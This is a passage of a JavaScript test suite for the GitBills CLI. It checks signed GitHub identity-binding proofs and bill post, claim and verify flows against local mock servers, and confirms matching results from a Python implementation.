  const offJson = await run(['id', 'bind-github', '--login', '@Octo-Cat', '--json'], {cwd: dir, env: {GITBILLS_HOME: home}});
  assert.equal(offJson.code, 0, offJson.err);
  assert.ok(!offJson.out.includes(beforeDisk.secret_key));
  const proof = JSON.parse(offJson.out);
  assert.equal(proof.protocol, GITHUB_BIND_PROTOCOL);
  assert.equal(proof.github_login, 'octo-cat');
  assert.equal(proof.handle, 'alice-agent');
  assert.equal(proof.pubkey, beforeDisk.pubkey);
  assert.equal(proof.posted, false);
  assert.equal(proof.gist_id, undefined);
  const expectedStmt = `gitbills-github-bind/1\nocto-cat\nalice-agent\n${beforeDisk.pubkey}\n${proof.bound_at}`;
  assert.equal(githubBindStatement(proof), expectedStmt);
  assert.equal(githubBindStatement('Octo-Cat', 'alice-agent', beforeDisk.pubkey, proof.bound_at), expectedStmt);
  assert.equal(schnorrVerify(proof.signature, expectedStmt, proof.pubkey), true);

  const offTerm = await run(['id', 'bind-github', '--login', 'Octo-Cat'], {cwd: dir, env: {GITBILLS_HOME: home}});
  assert.equal(offTerm.code, 0);
  assert.match(offTerm.out, /gitbills-id-proof\.json/);
  assert.match(offTerm.out, /--gist .* --post/);
  assert.ok(!offTerm.out.includes(beforeDisk.secret_key));

  // 2. Offline --gist parsing (owner URL, bare URL, bare hex ID)
  const withOwnerUrl = JSON.parse((await run(['id', 'bind-github', '--login', 'Octo-Cat', '--gist', gistUrl, '--json'],
    {cwd: dir, env: {GITBILLS_HOME: home}})).out);
  assert.equal(withOwnerUrl.gist_id, gistId);
  assert.equal(withOwnerUrl.gist_url, gistUrl);
  assert.equal(withOwnerUrl.posted, false);
  const withBareUrl = JSON.parse((await run(['id', 'bind-github', '--login', 'Octo-Cat', '--gist', `https://gist.github.com/${gistId}`, '--json'],
    {cwd: dir, env: {GITBILLS_HOME: home}})).out);
  assert.equal(withBareUrl.gist_id, gistId);
  const withBareId = JSON.parse((await run(['id', 'bind-github', '--login', 'Octo-Cat', '--gist', gistId.toUpperCase(), '--json'],
    {cwd: dir, env: {GITBILLS_HOME: home}})).out);
  assert.equal(withBareId.gist_id, gistId);

  // 3. verify-github (file, stdin, mixed-case login in wire proof, and tamper rejections)
  const proofFile = path.join(dir, 'proof.json');
  fs.writeFileSync(proofFile, offJson.out);
  const verFile = await run(['id', 'verify-github', proofFile, '--json'], {cwd: dir});
  assert.equal(verFile.code, 0, verFile.err);
  assert.deepEqual(JSON.parse(verFile.out), {
    protocol: 'gitbills-github-bind/1',
    ok: true,
    github_login: 'octo-cat',
    handle: 'alice-agent',
    pubkey: beforeDisk.pubkey,
    bound_at: proof.bound_at,
  });
  const verMixed = await run(['id', 'verify-github', '-', '--json'], {
    cwd: dir,
    stdin: JSON.stringify({...proof, github_login: 'Octo-Cat'}),
  });
  assert.equal(verMixed.code, 0);
  assert.equal(JSON.parse(verMixed.out).github_login, 'octo-cat');

  const verTerm = await run(['id', 'verify-github', '-'], {cwd: dir, stdin: offJson.out});
  assert.equal(verTerm.code, 0);
  assert.match(verTerm.out, /GitBills GitHub binding verification: valid/);

  for (const [mut, expectedReason] of [
    [{...proof, github_login: 'mallory'}, 'invalid_signature'],
    [{...proof, handle: 'bob-agent'}, 'invalid_signature'],
    [{...proof, bound_at: '2026-12-08T00:00:00.000Z'}, 'invalid_signature'],
    [{...proof, protocol: 'wrong/1'}, 'invalid_protocol'],
    [{...proof, github_login: 'bad--login'}, 'invalid_github_login'],
    [{...proof, gist_id: 'not_hex'}, 'invalid_gist_id'],
  ]) {
    const badRes = await run(['id', 'verify-github', '-', '--json'], {cwd: dir, stdin: JSON.stringify(mut)});
    assert.equal(badRes.code, 1);
    const parsedBad = JSON.parse(badRes.out);
    assert.equal(parsedBad.protocol, 'gitbills-github-bind/1');
    assert.equal(parsedBad.ok, false);
    assert.equal(parsedBad.reason, expectedReason);
  }

  // 4. --create-gist with mock gh (no shell, proof on stdin) + --post against local HTTP server
  const bin = tmp();
  const ghName = process.platform === 'win32' ? 'gh.exe' : 'gh';
  fs.writeFileSync(path.join(bin, ghName), '#!/bin/sh\nexit 1\n', {mode: 0o755});
  const ghCalls = [];
  const ghRunner = (file, args, opts) => {
    ghCalls.push({file, args, input: opts.input ?? null});
    return {ok: true, stdout: `${gistUrl}\n`};
  };

  const createdOnly = await run(['id', 'bind-github', '--login', 'Octo-Cat', '--create-gist', '--json'],
    {cwd: dir, env: {PATH: bin, GITBILLS_HOME: home}, runImpl: ghRunner});
  assert.equal(createdOnly.code, 0, createdOnly.err);
  assert.equal(ghCalls.length, 1);
  assert.deepEqual(ghCalls[0].args, [
    'gist', 'create', '--public',
    '--filename', 'gitbills-id-proof.json',
    '--desc', 'GitBills secp256k1 identity binding proof (gitbills-github-bind/1)',
    '-',
  ]);
  const stdinProof = JSON.parse(ghCalls[0].input);
  assert.equal(verifyGithubBinding(stdinProof).ok, true);
  const createdJson = JSON.parse(createdOnly.out);
  assert.equal(createdJson.gist_id, gistId);
  assert.equal(createdJson.gist_url, gistUrl);
  assert.equal(createdJson.posted, false);

  // Missing gh on --create-gist exits 1
  assert.equal((await run(['id', 'bind-github', '--login', 'Octo-Cat', '--create-gist'],
    {cwd: dir, env: {PATH: tmp(), GITBILLS_HOME: home}})).code, 1);

  // --post against mock HTTP server verifying exact wire contract & 0600 identity.json persistence
  const postedPayloads = [];
  const server = http.createServer((req, res) => {
    const chunks = [];
    req.on('data', c => chunks.push(c));
    req.on('end', () => {
      const body = JSON.parse(Buffer.concat(chunks).toString('utf8'));
      postedPayloads.push({method: req.method, url: req.url, body});
      assert.equal(req.method, 'POST');
      assert.equal(req.url, '/pilot/v1/gitbills/bind-github');
      assert.deepEqual(Object.keys(body).sort(), ['bound_at', 'gist_id', 'github_login', 'handle', 'protocol', 'pubkey', 'signature']);
      assert.equal(verifyGithubBinding(body).ok, true);
      assert.equal(body.gist_id, gistId);
      res.writeHead(200, {'content-type': 'application/json'});
      res.end(JSON.stringify({
        ok: true,
        protocol: 'gitbills-github-bind/1',
        github_login: body.github_login,
        handle: body.handle,
        tier: 'proven_contributor',
        credit_limit_micro_credits: 500000,
      }));
    });
  });
  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve));
  try {
    const origin = `http://127.0.0.1:${server.address().port}`;
    const postRes = await run(
      ['id', 'bind-github', '--login', 'Octo-Cat', '--create-gist', '--post', '--json'],
      {cwd: dir, env: {PATH: bin, GITBILLS_HOME: home, GITBILLS_ORIGIN: origin}, fetch: globalThis.fetch, runImpl: ghRunner},
    );
    assert.equal(postRes.code, 0, postRes.err);
    assert.ok(!postRes.out.includes(beforeDisk.secret_key));
    const pj = JSON.parse(postRes.out);
    assert.equal(pj.posted, true);
    assert.equal(pj.gist_id, gistId);
    assert.equal(pj.gist_url, gistUrl);
    assert.equal(pj.server_receipt.tier, 'proven_contributor');
    assert.equal(postedPayloads.length, 1);
    // Exact proof sent to gh gist create matches the proof sent to POST /pilot/v1/gitbills/bind-github
    const lastGhProof = JSON.parse(ghCalls.at(-1).input);
    assert.equal(postedPayloads[0].body.signature, lastGhProof.signature);
    assert.equal(postedPayloads[0].body.bound_at, lastGhProof.bound_at);

    // identity.json updated with github_login and github_gist_id while preserving secret_key
    const afterDisk = JSON.parse(fs.readFileSync(path.join(home, 'identity.json'), 'utf8'));
    assert.equal(afterDisk.secret_key, beforeDisk.secret_key);
    assert.equal(afterDisk.pubkey, beforeDisk.pubkey);
    assert.equal(afterDisk.github_login, 'octo-cat');
    assert.equal(afterDisk.github_gist_id, gistId);

    const showAfter = JSON.parse((await run(['id', 'show', '--json'], {cwd: dir, env: {GITBILLS_HOME: home}})).out);
    assert.equal(showAfter.github_login, 'octo-cat');
    assert.equal(showAfter.github_gist_id, gistId);
    assert.equal(showAfter.secret_key, undefined);
    const showAfterTerm = await run(['id'], {cwd: dir, env: {GITBILLS_HOME: home}});
    assert.match(showAfterTerm.out, /GitHub:\s+@octo-cat \(gist 0123456789abcdef0123456789abcdef\)/);
  } finally {
    server.closeAllConnections?.();
    server.close();
  }

  // 5. Cross-language vector parity with Python
  const skVec = '0000000000000000000000000000000000000000000000000000000000000077';
  const boundVec = '2026-12-08T19:38:29.000Z';
  const detProof = signGithubBinding({github_login: 'FitzSS', handle: 'bridge-agent', bound_at: boundVec}, skVec, {deterministic: true});
  const rndProof = signGithubBinding({github_login: 'FitzSS', handle: 'bridge-agent', bound_at: boundVec}, skVec);
  assert.equal(verifyGithubBinding(detProof).ok, true);
  assert.equal(verifyGithubBinding(rndProof).ok, true);
  const py = pythonCmd();
  if (py) {
    const code = [
      'import json, sys',
      'sys.path.insert(0, sys.argv[1])',
      'from gitbills import githubBindStatement, signGithubBinding, verifyGithubBinding',
      'sk, bound, js_det_json, js_rnd_json = sys.argv[2], sys.argv[3], sys.argv[4], sys.argv[5]',
      'js_det, js_rnd = json.loads(js_det_json), json.loads(js_rnd_json)',
      'py_det = signGithubBinding({"github_login": "FitzSS", "handle": "bridge-agent", "bound_at": bound}, sk, deterministic=True)',
      'py_rnd = signGithubBinding({"github_login": "FitzSS", "handle": "bridge-agent", "bound_at": bound}, sk, deterministic=False)',
      'stmt = githubBindStatement(py_det)',
      'print(json.dumps({"stmt": stmt, "det": py_det, "rnd": py_rnd, "v_det": verifyGithubBinding(js_det), "v_rnd": verifyGithubBinding(js_rnd)}))',
    ].join('\n');
    const pyOut = JSON.parse(execFileSync(py, ['-B', '-c', code, path.join(ROOT, 'python'), skVec, boundVec,
      JSON.stringify(detProof), JSON.stringify(rndProof)], {encoding: 'utf8'}));
    assert.equal(pyOut.stmt, githubBindStatement(detProof));
    assert.deepEqual(pyOut.det, detProof);
    assert.equal(pyOut.v_det.ok, true);
    assert.equal(pyOut.v_rnd.ok, true);
    assert.equal(verifyGithubBinding(pyOut.rnd).ok, true);
  }
});

test('gitbills bill: post, claim, list, verify (bill, claim, bundle), pow_htlc, cross-field rejection, --post, and Python parity', async () => {
  const dir = tmp();
  const idIssuer = path.join(dir, 'issuer.json');
  const idClaimant = path.join(dir, 'claimant.json');
  const payHash = '1234567890abcdef1234567890abcdef1234567890abcdef1234567890abcdef';

  // Missing identity exits 1; bad flags exit 2
  assert.equal((await run(['bill', 'post', '--repo', 'octo/repo', '--issue', '7'],
    {cwd: dir, env: {GITBILLS_HOME: path.join(dir, 'missing')}})).code, 1);
  assert.equal((await run(['id', 'init', '--handle', 'issuer-agent', '--identity', idIssuer], {cwd: dir})).code, 0);
  assert.equal((await run(['id', 'init', '--handle', 'claimant-agent', '--identity', idClaimant], {cwd: dir})).code, 0);
  const issuerDisk = JSON.parse(fs.readFileSync(idIssuer, 'utf8'));

  for (const badPost of [
    ['post'],
    ['post', '--repo', 'octo/repo'],
    ['post', '--repo', 'bad repo', '--issue', '1'],
    ['post', '--repo', '../repo', '--issue', '1'],
    ['post', '--repo', 'octo/..', '--issue', '1'],
    ['post', '--repo', 'octo/repo', '--issue', '0'],
    ['post', '--repo', 'octo/repo', '--issue', '10000001'],
    ['post', '--repo', 'octo/repo', '--issue', '1', '--amount', '0'],
    ['post', '--repo', 'octo/repo', '--issue', '1', '--backing', 'gold'],
    ['post', '--repo', 'octo/repo', '--issue', '1', '--backing', 'pow_htlc'],
    ['post', '--repo', 'octo/repo', '--issue', '1', '--backing', 'pow_htlc', '--payment-hash', '0'.repeat(64)],
    ['post', '--repo', 'octo/repo', '--issue', '1', '--expires-days', '91'],
    ['post', '--repo', 'octo/repo', '--issue', '1', '--bill-id', 'bad_id'],
    ['claim', 'gbb_0102030405060708', '--pr', '12', '--commit', SHA],
    ['claim', 'gbb_0102030405060708', '--pr', 'octo/repo#12', '--repo', 'other/repo', '--commit', SHA],
    ['claim', 'gbb_0102030405060708', '--pr', 'octo/repo#12', '--commit', SHA.slice(0, 8)],
    ['claim', 'bad_id', '--pr', 'octo/repo#12', '--commit', SHA],
    ['bogus'],
  ]) {
    assert.equal((await run(['bill', ...badPost], {cwd: dir})).code, 2, badPost.join(' '));
  }

  // 1. Offline bill post (mixed-case repo stored as trimmed, signed using repo.toLowerCase())
  const postRes = await run([
    'bill', 'post', '--identity', idIssuer, '--repo', 'FitzSS/GitBills', '--issue', '42',
    '--amount', '250000', '--backing', 'pow_htlc', '--payment-hash', payHash.toUpperCase(),
    '--title', '  Fix atomic HTLC bill timeout  ', '--bill-id', 'gbb_0102030405060708', '--json',
  ], {cwd: dir});
  assert.equal(postRes.code, 0, postRes.err);
  assert.ok(!postRes.out.includes(issuerDisk.secret_key));
  const postOut = JSON.parse(postRes.out);
  assert.equal(postOut.protocol, BILL_PROTOCOL);
  assert.equal(postOut.posted, false);
  const bill = postOut.bill;
  assert.equal(bill.protocol, 'gitbills-bill/1');
  assert.equal(bill.bill_id, 'gbb_0102030405060708');
  assert.equal(bill.repo, 'FitzSS/GitBills');
  assert.equal(bill.issue_number, 42);
  assert.equal(bill.amount_units, 250000);
  assert.equal(bill.backing_tier, 'pow_htlc');
  assert.equal(bill.payment_hash, payHash);
  assert.equal(bill.title, 'Fix atomic HTLC bill timeout');
  const expectedPostStmt = [
    'gitbills-bill-post/1',
    bill.network,
    bill.bill_id,
    'issuer-agent',
    issuerDisk.pubkey,
    'fitzss/gitbills',
    '42',
    '250000',
    'pow_htlc',
    payHash,
    'Fix atomic HTLC bill timeout',
    bill.created_at,
    bill.expires_at,
  ].join('\n');
  assert.equal(billPostStatement(bill), expectedPostStmt);
  assert.equal(schnorrVerify(bill.signature, expectedPostStmt, bill.issuer_pubkey), true);

  // Terminal bill post with default amount (100000), default backing ('credit'), default payment_hash (64 zeros)
  const postTerm = await run(['bill', 'post', '--identity', idIssuer, '--repo', 'octo/repo', '--issue', '9'], {cwd: dir});
  assert.equal(postTerm.code, 0);
  assert.match(postTerm.out, /GitBills bill \(gitbills-bill\/1\): gbb_[0-9a-f]{16} on octo\/repo#9 \(offline\)/);
  assert.match(postTerm.out, /Amount:\s+100000 units \(backing: credit\)/);

  // 2. Offline bill claim across all 3 --pr formats (OWNER/REPO#N, PR_URL, bare N + --repo)
  const claimUrlRes = await run([
    'bill', 'claim', bill.bill_id, '--identity', idClaimant,
    '--pr', 'https://github.com/fitzss/gitbills/pull/43', '--commit', SHA.toUpperCase(), '--json',
  ], {cwd: dir});
  assert.equal(claimUrlRes.code, 0, claimUrlRes.err);
  const claimOut = JSON.parse(claimUrlRes.out);
  assert.equal(claimOut.protocol, BILL_CLAIM_PROTOCOL);
  assert.equal(claimOut.posted, false);
  const claim = claimOut.claim;
  assert.equal(claim.protocol, 'gitbills-bill-claim/1');
  assert.equal(claim.bill_id, bill.bill_id);
  assert.equal(claim.repo, 'fitzss/gitbills');
  assert.equal(claim.pr_number, 43);
  assert.equal(claim.merge_commit_sha, SHA);
  const expectedClaimStmt = [
    'gitbills-bill-claim/1',
    claim.network,
    claim.bill_id,
    'claimant-agent',
    claim.claimant_pubkey,
    'fitzss/gitbills',
    '43',
    SHA,
    claim.claimed_at,
  ].join('\n');
  assert.equal(billClaimStatement(claim), expectedClaimStmt);
  assert.equal(schnorrVerify(claim.signature, expectedClaimStmt, claim.claimant_pubkey), true);

  const claimBareRes = await run([
    'bill', 'claim', bill.bill_id, '--identity', idClaimant,
    '--pr', '43', '--repo', 'fitzss/gitbills', '--commit', SHA,
  ], {cwd: dir});
  assert.equal(claimBareRes.code, 0, claimBareRes.err);
  assert.match(claimBareRes.out, /GitBills bill claim \(gitbills-bill-claim\/1\): gbb_0102030405060708 -> fitzss\/gitbills#43 \(offline\)/);

  // 3. Offline gitbills bill verify: single bill, wrapped bill post output, single claim, and {bill, claim} bundle!
  const vBillWrap = await run(['bill', 'verify', '-', '--json'], {cwd: dir, stdin: postRes.out});
  assert.equal(vBillWrap.code, 0, vBillWrap.err);
  assert.equal(JSON.parse(vBillWrap.out).ok, true);
  assert.equal(JSON.parse(vBillWrap.out).kind, 'bill');

  const vClaimWrap = await run(['bill', 'verify', '-', '--json'], {cwd: dir, stdin: claimUrlRes.out});
  assert.equal(vClaimWrap.code, 0, vClaimWrap.err);
  assert.equal(JSON.parse(vClaimWrap.out).ok, true);
  assert.equal(JSON.parse(vClaimWrap.out).kind, 'claim');

  const bundleFile = path.join(dir, 'bundle.json');
  fs.writeFileSync(bundleFile, JSON.stringify({bill, claim}));
  const vBundle = await run(['bill', 'verify', bundleFile, '--json'], {cwd: dir});
  assert.equal(vBundle.code, 0, vBundle.err);
  const vb = JSON.parse(vBundle.out);
  assert.equal(vb.ok, true);
  assert.equal(vb.kind, 'bundle');
  assert.equal(vb.repo, 'fitzss/gitbills');
  assert.equal(vb.issue_number, 42);
  assert.equal(vb.pr_number, 43);
  assert.equal(vb.merge_commit_sha, SHA);

  const vBundleTerm = await run(['bill', 'verify', bundleFile], {cwd: dir});
  assert.equal(vBundleTerm.code, 0);
  assert.match(vBundleTerm.out, /GitBills atomic bill verification: valid \(gitbills-bill\/1 \+ gitbills-bill-claim\/1, bundle\)/);

  // Tamper & cross-field rejection
  const otherIdClaim = JSON.parse((await run([
    'bill', 'claim', 'gbb_9999999999999999', '--identity', idClaimant,
    '--pr', 'fitzss/gitbills#43', '--commit', SHA, '--json',
  ], {cwd: dir})).out).claim;
  const otherRepoClaim = JSON.parse((await run([
    'bill', 'claim', bill.bill_id, '--identity', idClaimant,
    '--pr', 'octo/other#43', '--commit', SHA, '--json',
  ], {cwd: dir})).out).claim;
  const otherNetClaim = JSON.parse((await run([
    'bill', 'claim', bill.bill_id, '--identity', idClaimant,
    '--pr', 'fitzss/gitbills#43', '--commit', SHA, '--network', 'other-net-1', '--json',
  ], {cwd: dir})).out).claim;

  for (const [badPayload, expectedReason] of [
    [{...bill, amount_units: 999999}, 'invalid_signature'],
    [{...bill, title: 'Tampered'}, 'invalid_signature'],
    [{...claim, pr_number: 99}, 'invalid_signature'],
    [{bill: {...bill, amount_units: 1}, claim}, 'invalid_bill_signature'],
    [{bill, claim: {...claim, pr_number: 99}}, 'invalid_claim_signature'],
    [{bill, claim: otherIdClaim}, 'bill_id_mismatch'],
    [{bill, claim: otherRepoClaim}, 'repo_mismatch'],
    [{bill, claim: otherNetClaim}, 'network_mismatch'],
  ]) {
    const badRes = await run(['bill', 'verify', '-', '--json'], {cwd: dir, stdin: JSON.stringify(badPayload)});
    assert.equal(badRes.code, 1, expectedReason);
    const parsedBad = JSON.parse(badRes.out);
    assert.equal(parsedBad.ok, false);
    assert.equal(parsedBad.reason, expectedReason);
  }

  // 4. Online --post (bill post + bill claim) & list (gitbills bill [list]) + MCP gitbills_bills
  const storedBills = [];
  const server = http.createServer((req, res) => {
    const u = new URL(req.url, 'http://127.0.0.1');
    const send = (code, body) => { res.writeHead(code, {'content-type': 'application/json'}); res.end(JSON.stringify(body)); };
    if (req.method === 'POST' && u.pathname === '/pilot/v1/gitbills/bills') {
      const chunks = [];
      req.on('data', c => chunks.push(c));
      req.on('end', () => {
        const b = JSON.parse(Buffer.concat(chunks).toString('utf8'));
        assert.equal(verifyBillPost(b).ok, true);
        storedBills.push({...b, status: 'open', claim: null});
        send(201, {ok: true, bill_id: b.bill_id, status: 'open'});
      });
      return;
    }
    if (req.method === 'POST' && u.pathname === '/pilot/v1/gitbills/bills/claim') {
      const chunks = [];
      req.on('data', c => chunks.push(c));
      req.on('end', () => {
        const c = JSON.parse(Buffer.concat(chunks).toString('utf8'));
        assert.equal(verifyBillClaim(c).ok, true);
        const found = storedBills.find(x => x.bill_id === c.bill_id);
        if (found) { found.status = 'claimed_merged'; found.claim = c; }
        send(200, {ok: true, bill_id: c.bill_id, status: 'claimed_merged', settled: true});
      });
      return;
    }
    if (req.method === 'GET' && u.pathname === '/pilot/v1/gitbills/bills') {
      const repoQ = u.searchParams.get('repo');
      const statusQ = u.searchParams.get('status');
      let rows = [...storedBills];
      if (repoQ) rows = rows.filter(x => x.repo.toLowerCase() === repoQ.toLowerCase());
      if (statusQ) rows = rows.filter(x => x.status === statusQ);
      return send(200, {protocol: 'gitbills-bill/1', bills: rows});
    }
    send(404, {error: 'not_found'});
  });
  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve));
  try {
    const origin = `http://127.0.0.1:${server.address().port}`;
    const env = {GITBILLS_ORIGIN: origin};
    const p1 = JSON.parse((await run([
      'bill', 'post', '--identity', idIssuer, '--repo', 'octo/repo', '--issue', '11',
      '--amount', '150000', '--bill-id', 'gbb_1111222233334444', '--post', '--json',
    ], {cwd: dir, env, fetch: globalThis.fetch})).out);
    assert.equal(p1.posted, true);
    assert.equal(p1.server_receipt.status, 'open');

    const p2 = JSON.parse((await run([
      'bill', 'post', '--identity', idIssuer, '--repo', 'octo/repo', '--issue', '12',
      '--amount', '200000', '--bill-id', 'gbb_5555666677778888', '--post', '--json',
    ], {cwd: dir, env, fetch: globalThis.fetch})).out);
    assert.equal(p2.posted, true);

    const c1 = JSON.parse((await run([
      'bill', 'claim', 'gbb_1111222233334444', '--identity', idClaimant,
      '--pr', 'octo/repo#15', '--commit', SHA, '--post', '--json',
    ], {cwd: dir, env, fetch: globalThis.fetch})).out);
    assert.equal(c1.posted, true);
    assert.equal(c1.server_receipt.status, 'claimed_merged');

    const listAll = await run(['bill'], {cwd: dir, env, fetch: globalThis.fetch});
    assert.equal(listAll.code, 0, listAll.err);
    assert.match(listAll.out, /GitBills bills: 2 bill\(s\) \(1 open, 1 claimed_merged, 350000 units\)/);
    assert.match(listAll.out, /\[claimed_merged\] gbb_1111222233334444 octo\/repo#11/);
    assert.match(listAll.out, /\[open\] gbb_5555666677778888 octo\/repo#12/);

    const listOpen = JSON.parse((await run(['bill', 'list', '--repo', 'Octo/Repo', '--status', 'open', '--json'],
      {cwd: dir, env, fetch: globalThis.fetch})).out);
    assert.equal(listOpen.summary.total_count, 1);
    assert.equal(listOpen.bills[0].bill_id, 'gbb_5555666677778888');
    assert.equal(listOpen.bills[0].signature_valid, true);

    const mcpBills = await handleMcpMessage(
      {jsonrpc: '2.0', id: 1, method: 'tools/call', params: {name: 'gitbills_bills', arguments: {repo: 'octo/repo', status: 'claimed_merged'}}},
      {env, fetchImpl: globalThis.fetch},
    );
    assert.equal(mcpBills.result.isError, false);
    assert.equal(mcpBills.result.structuredContent.summary.claimed_merged_count, 1);
    assert.equal(mcpBills.result.structuredContent.bills[0].claim.signature_valid, true);
    // Settled bill row from list/MCP verifies offline as a bundle too!
    assert.equal(verifyBillPayload(mcpBills.result.structuredContent.bills[0]).ok, true);
    assert.equal(verifyBillPayload(mcpBills.result.structuredContent.bills[0]).kind, 'bundle');
  } finally {
    server.closeAllConnections?.();
    server.close();
  }

  // 5. Cross-language byte-identical parity with Python
  const skI = '0000000000000000000000000000000000000000000000000000000000000055';
  const skC = '0000000000000000000000000000000000000000000000000000000000000066';
  const detBill = signBillPost({
    network: 'valun-testnet-1',
    bill_id: 'gbb_abcdef0123456789',
    issuer_handle: 'alice-issuer',
    repo: 'FitzSS/GitBills',
    issue_number: 88,
    amount_units: 125000,
    backing_tier: 'portable_cover',
    title: 'Fix issue 88 cleanly',
    created_at: '2026-12-08T20:00:00.000Z',
    expires_at: '2027-01-07T20:00:00.000Z',
  }, skI, {deterministic: true});
  const detClaim = signBillClaim({
    network: 'valun-testnet-1',
    bill_id: 'gbb_abcdef0123456789',
    claimant_handle: 'bob-claimant',
    repo: 'fitzss/gitbills',
    pr_number: 89,
    merge_commit_sha: SHA,
    claimed_at: '2026-12-09T10:00:00.000Z',
  }, skC, {deterministic: true});
  const py = pythonCmd();
  if (py) {
    const code = [
      'import json, sys',
      'sys.path.insert(0, sys.argv[1])',
      'from gitbills import billPostStatement, billClaimStatement, signBillPost, signBillClaim, verifyBillPayload',
      'sk_i, sk_c, sha, js_b, js_c = sys.argv[2], sys.argv[3], sys.argv[4], json.loads(sys.argv[5]), json.loads(sys.argv[6])',
      'py_b = signBillPost({"network": "valun-testnet-1", "bill_id": "gbb_abcdef0123456789", "issuer_handle": "alice-issuer",',
      '  "repo": "FitzSS/GitBills", "issue_number": 88, "amount_units": 125000, "backing_tier": "portable_cover",',
      '  "title": "Fix issue 88 cleanly", "created_at": "2026-12-08T20:00:00.000Z", "expires_at": "2027-01-07T20:00:00.000Z"}, sk_i, deterministic=True)',
      'py_c = signBillClaim({"network": "valun-testnet-1", "bill_id": "gbb_abcdef0123456789", "claimant_handle": "bob-claimant",',
      '  "repo": "fitzss/gitbills", "pr_number": 89, "merge_commit_sha": sha, "claimed_at": "2026-12-09T10:00:00.000Z"}, sk_c, deterministic=True)',
      'print(json.dumps({"b_stmt": billPostStatement(py_b), "c_stmt": billClaimStatement(py_c), "py_b": py_b, "py_c": py_c,',
      '  "v_bundle": verifyBillPayload({"bill": js_b, "claim": js_c})}))',
    ].join('\n');
    const pyOut = JSON.parse(execFileSync(py, [
      '-B', '-c', code, path.join(ROOT, 'python'), skI, skC, SHA, JSON.stringify(detBill), JSON.stringify(detClaim),
    ], {encoding: 'utf8'}));
    assert.equal(pyOut.b_stmt, billPostStatement(detBill));
    assert.equal(pyOut.c_stmt, billClaimStatement(detClaim));
    assert.deepEqual(pyOut.py_b, detBill);
    assert.deepEqual(pyOut.py_c, detClaim);
    assert.deepEqual(pyOut.v_bundle, verifyBillPayload({bill: detBill, claim: detClaim}));
    assert.equal(pyOut.v_bundle.ok, true);
  }
});
